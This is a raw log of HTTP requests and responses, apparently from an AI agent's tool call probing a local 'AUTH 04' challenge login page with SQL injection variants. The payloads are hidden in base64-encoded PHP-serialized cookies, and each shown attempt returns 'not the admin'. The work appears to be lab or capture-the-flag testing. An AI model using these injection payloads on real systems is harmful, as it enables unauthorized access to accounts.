<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

<center><h3>User: admin' or '1'='1 <br>Oh Sorry but...you are not the admin :( </h3></center></body>
</html>


Keyword Match [not the admin]:
  74 |         <button type="submit">Login</button>
  75 |     </form>
  76 | 
  77 > <center><h3>User: admin' or '1'='1 <br>Oh Sorry but...you are not the admin :( </h3></center></body>
                                                                      ^~~~~~~~~~~~~~                       
  78 | </html>
  79 | 
  80 | 


--- Request #10 ---
URL: http://127.0.0.1:32812/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3199 bytes
Duration: 27ms
request #10 packet (preview):
GET /index.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32812/index.php
Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjE2OiJhZG1pbicgb3IgJzEnPScxIjtzOjg6InBhc3N3b3JkIjtzOjExOiInIG9yICcxJz0nMSI7fQ%3D%3D


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-799467640.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 12:04:22 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3199


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

<center><h3>User: admin' or '1'='1 <br>Oh Sorry but...you are not the admin :( </h3></center></body>
</html>


Keyword Match [not the admin]:
  74 |         <button type="submit">Login</button>
  75 |     </form>
  76 | 
  77 > <center><h3>User: admin' or '1'='1 <br>Oh Sorry but...you are not the admin :( </h3></center></body>
                                                                      ^~~~~~~~~~~~~~                       
  78 | </html>
  79 | 
  80 | 


--- Request #11 ---
URL: http://127.0.0.1:32812/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3199 bytes
Duration: 40ms
request #11 packet (preview):
GET /index.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32812/index.php
Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjE2OiJhZG1pbicgb3IgJzEnPScxIjtzOjg6InBhc3N3b3JkIjtzOjEzOiInKSBvciAoJzEnPScxIjt9


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3739828674.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 12:04:22 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3199


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed the width of the screen */
            height: auto; /* Maintain aspect ratio */
        }
        form {
            margin-top: 20px; /* Add space above the form */
            background-color: #FFFFFF; /* White background for the form */
            padding: 20px; /* Padding inside the form */
            border-radius: 10px; /* Rounded corners for the form */
            display: inline-block; /* Center the form on the page */
            box-shadow: 0 0 10px #000000; /* Subtle shadow around the form */
        }
        input[type="text"], input[type="password"] {
            margin: 10px 0; /* Margin for top and bottom */
            padding: 10px; /* Padding inside the input fields */
            width: 200px; /* Set width for input fields */
            border: 1px solid #ddd; /* Subtle border style */
            border-radius: 5px; /* Rounded corners for the input fields */
        }
        button {
            background-color: #6495ED; /* Cornflower blue background for the button */
            color: #FFFFFF; /* White text color */
            padding: 10px 20px; /* Padding inside the button */
            border: none; /* No border for the button */
            border-radius: 5px; /* Rounded corners for the button */
            cursor: pointer; /* Pointer cursor on hover */
            font-size: 16px; /* Larger text for the button */
        }
        button:hover {
            background-color: #4169E1; /* Slightly darker blue on hover */
        }
    </style>
</head>
<body>
    <h1>Welcome to Springfield!</h1>
    <form action="index.php" method="POST">
        Username: <input type="text" name="username"><br>
        Password: <input type="password" name="password"><br>
        <button type="submit">Login</button>
    </form>

<center><h3>User: admin' or '1'='1 <br>Oh Sorry but...you are not the admin :( </h3></center></body>
</html>


Keyword Match [not the admin]:
  74 |         <button type="submit">Login</button>
  75 |     </form>
  76 | 
  77 > <center><h3>User: admin' or '1'='1 <br>Oh Sorry but...you are not the admin :( </h3></center></body>
                                                                      ^~~~~~~~~~~~~~                       
  78 | </html>
  79 | 
  80 | 


--- Request #12 ---
URL: http://127.0.0.1:32812/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 3199 bytes
Duration: 46ms
request #12 packet (preview):
GET /index.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: http://127.0.0.1:32812/index.php
Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjE2OiJhZG1pbicgb3IgJzEnPScxIjtzOjg6InBhc3N3b3JkIjtzOjE2OiInIG9yICcxJz0nMScgLS0gIjt9


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-756533885.txt
Response:
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 12:04:22 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3199


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 04</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image: url('./static/springfield_background.jpg'); /* An image of Springfield */
            background-size: cover; /* Cover the entire background */
            background-repeat: no-repeat; /* Do not repeat the background */
            font-family: 'Arial', sans-serif; /* Clean, simple font */
            text-align: center; /* Centering text */
            height: 100vh; /* Full height of the viewport */
            display: flex; /* Enables flexbox */
            flex-direction: column; /* Stack children vertically */
            justify-content: center; /* Center vertically */
            align-items: center; /* Center horizontally */
            margin: 0; /* Remove default margin */
            padding: 0; /* Remove default padding */
        }
        h1, h2, h3 {
            text-shadow: 2px 2px #000000; /* Black shadow for more readability */
            color: #FFFFFF; /* White text color */
        }
        img {
            max-width: 80%; /* Ensure image does not exceed t
[info] ... (output truncated at 50000 bytes, see full results in saved file)
[info] multi-packet summary: requests=16, sent=16, responses=16, filtered=0, errors=0, status=map[200:16]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/15_session_20261130_2ce22/task_react-http12700132812the_main_goal_o-3MpGdPvS/tool_calls/6_do_http_request_sqli_variants_batch2/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/15_session_20261130_2ce22/task_react-http12700132812the_main_goal_o-3MpGdPvS/tool_calls/6_do_http_request_sqli_variants_batch2/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/15_session_20261130_2ce22/task_react-http12700132812the_main_goal_o-3MpGdPvS/tool_calls/6_do_http_request_sqli_variants_batch2/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/15_session_20261130_2ce22/task_react-http12700132812the_main_goal_o-3MpGdPvS/tool_calls/6_do_http_request_sqli_variants_batch2/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/15_session_20261130_2ce22/task_react-http12700132812the_main_goal_o-3MpGdPvS/tool_calls/6_do_http_request_sqli_variants_batch2/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/15_session_20261130_2ce22/task_react-http12700132812the_main_goal_o-3MpGdPvS/tool_calls/6_do_http_request_sqli_variants_batch2/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/15_session_20261130_2ce22/task_react-http12700132812the_main_goal_o-3MpGdPvS/tool_calls/6_do_http_request_sqli_variants_batch2/manifest.json)
